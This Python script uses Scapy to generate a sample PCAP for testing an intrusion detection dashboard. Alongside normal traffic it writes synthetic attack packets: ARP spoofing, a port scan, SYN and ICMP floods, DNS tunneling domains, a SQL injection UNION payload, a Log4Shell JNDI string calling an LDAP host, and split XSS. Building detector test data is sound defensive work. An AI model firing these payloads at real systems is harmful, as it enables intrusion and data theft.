"""
Generate a ready-to-test sample PCAP file for AetherScope offline ingestion.

Creates ``samples/aetherscope_demo.pcap`` containing realistic normal baseline
flows alongside multi-layer attacks (Port Scan, TCP SYN Flood, ARP Spoofing,
ICMP Flood, DNS Tunneling, URL-encoded & segmented Web Exploits, and Cleartext
Credential Leaks) so evaluators can test the dashboard without root privileges.

Usage:
    python samples/generate_sample_pcap.py
"""

from pathlib import Path
from typing import List

from scapy.all import ARP, DNS, DNSQR, ICMP, IP, TCP, UDP, Ether, Packet, Raw, wrpcap  # type: ignore[attr-defined]


def build_demo_pcap_packets(base_ts: float = 1700000000.0) -> List[Packet]:
    """Builds a compact multi-layer Scapy packet list for offline PCAP demos."""
    packets: List[Packet] = []
    ts = base_ts

    def _add(pkt: Packet, delta: float = 0.05) -> None:
        nonlocal ts
        pkt.time = ts
        packets.append(pkt)
        ts += delta

    # 1. Normal Warmup Background Traffic (HTTP, DNS, ICMP)
    sources = ["192.168.1.10", "192.168.1.15", "192.168.1.22"]
    domains = ["google.com", "github.com", "cloudflare.com", "python.org"]
    for i in range(90):
        src = sources[i % len(sources)]
        kind = i % 3
        if kind == 0:
            sport = 41000 + i
            _add(Ether() / IP(src=src, dst="192.168.1.1") / TCP(sport=sport, dport=80, flags="S"), 0.02)
            _add(
                Ether()
                / IP(src=src, dst="192.168.1.1")
                / TCP(sport=sport, dport=80, flags="PA")
                / Raw(load=b"GET /health HTTP/1.1\r\nHost: app.local\r\n\r\n"),
                0.35,
            )
        elif kind == 1:
            _add(
                Ether()
                / IP(src=src, dst="8.8.8.8")
                / UDP(sport=52000 + i, dport=53)
                / DNS(rd=1, qd=DNSQR(qname=domains[i % len(domains)])),
                0.35,
            )
        else:
            _add(Ether() / IP(src=src, dst="192.168.1.1") / ICMP(), 0.35)

    # 2. ARP Spoofing (conflicting MAC addresses claiming 192.168.1.1)
    _add(
        Ether(src="00:11:22:33:44:55", dst="ff:ff:ff:ff:ff:ff")
        / ARP(op=2, psrc="192.168.1.1", pdst="192.168.1.255", hwsrc="00:11:22:33:44:55"),
        0.5,
    )
    _add(
        Ether(src="aa:bb:cc:dd:ee:ff", dst="ff:ff:ff:ff:ff:ff")
        / ARP(op=2, psrc="192.168.1.1", pdst="192.168.1.255", hwsrc="aa:bb:cc:dd:ee:ff"),
        1.0,
    )

    # 3. Reconnaissance Port Scan (15 distinct ports)
    scan_ports = [21, 22, 23, 25, 53, 80, 110, 139, 443, 445, 3306, 3389, 5432, 8080, 8443]
    for idx, port in enumerate(scan_ports):
        _add(
            Ether()
            / IP(src="10.0.0.77", dst="192.168.1.10")
            / TCP(sport=55000 + idx, dport=port, flags="S"),
            0.05,
        )
    ts += 1.0

    # 4. TCP SYN Flood (40 SYNs, 0 ACKs)
    for idx in range(40):
        _add(
            Ether()
            / IP(src="192.168.1.250", dst="192.168.1.10")
            / TCP(sport=31000 + idx, dport=80, flags="S"),
            0.02,
        )
    ts += 1.0

    # 5. ICMP Flood (30 rapid pings)
    for _ in range(30):
        _add(Ether() / IP(src="10.0.0.210", dst="192.168.1.10") / ICMP(), 0.04)
    ts += 1.0

    # 6. DNS Tunneling (high-entropy subdomains)
    tunnel_domains = [
        "a8f3b9c0192e48b1104e7a889b.tunnel.exfil-c2.net",
        "mzxw6ytboi5gi3tpnbswy3dpeb3w64tmmq.exfil.darkops.io",
        "k9x2m7p4q1w8z3v6n5b0c2f4h7j9l1r3t5.ns1.botnet-dns.xyz",
    ]
    for idx, qname in enumerate(tunnel_domains):
        _add(
            Ether()
            / IP(src="192.168.1.188", dst="8.8.8.8")
            / UDP(sport=56000 + idx, dport=53)
            / DNS(rd=1, qd=DNSQR(qname=qname)),
            0.2,
        )
    ts += 1.0

    # 7. Layer 7 Web Exploits (Raw + URL-encoded + TCP-segmented) + Credential Leaks
    _add(
        Ether()
        / IP(src="10.0.0.133", dst="192.168.1.10")
        / TCP(sport=44001, dport=80, flags="PA")
        / Raw(load=b"GET /search?q=%27%20UNION%20SELECT%20username,password%20FROM%20users-- HTTP/1.1\r\n\r\n"),
        0.3,
    )
    _add(
        Ether()
        / IP(src="10.0.0.133", dst="192.168.1.10")
        / TCP(sport=44002, dport=80, flags="PA")
        / Raw(load=b"GET /login HTTP/1.1\r\nUser-Agent: ${jndi:ldap://192.168.1.50:1389/Exploit}\r\n\r\n"),
        0.3,
    )
    # Segmented XSS across 2 TCP frames on same 4-tuple (requires TCP stream reassembly)
    _add(
        Ether()
        / IP(src="10.0.0.134", dst="192.168.1.10")
        / TCP(sport=44003, dport=80, flags="PA")
        / Raw(load=b"GET /comment?msg=<scr"),
        0.1,
    )
    _add(
        Ether()
        / IP(src="10.0.0.134", dst="192.168.1.10")
        / TCP(sport=44003, dport=80, flags="PA")
        / Raw(load=b"ipt>alert(1)</script> HTTP/1.1\r\n\r\n"),
        0.3,
    )
    # Cleartext Credential Leak
    _add(
        Ether()
        / IP(src="192.168.1.75", dst="192.168.1.10")
        / TCP(sport=46001, dport=80, flags="PA")
        / Raw(load=b"POST /api/auth HTTP/1.1\r\n\r\nusername=admin&password=SuperSecretPassword123!"),
        0.3,
    )

    return packets


def main() -> None:
    out_path = Path(__file__).resolve().parent / "aetherscope_demo.pcap"
    pkts = build_demo_pcap_packets()
    wrpcap(str(out_path), pkts)
    print(f"Generated {len(pkts)} packets -> {out_path} ({out_path.stat().st_size} bytes)")


if __name__ == "__main__":
    main()
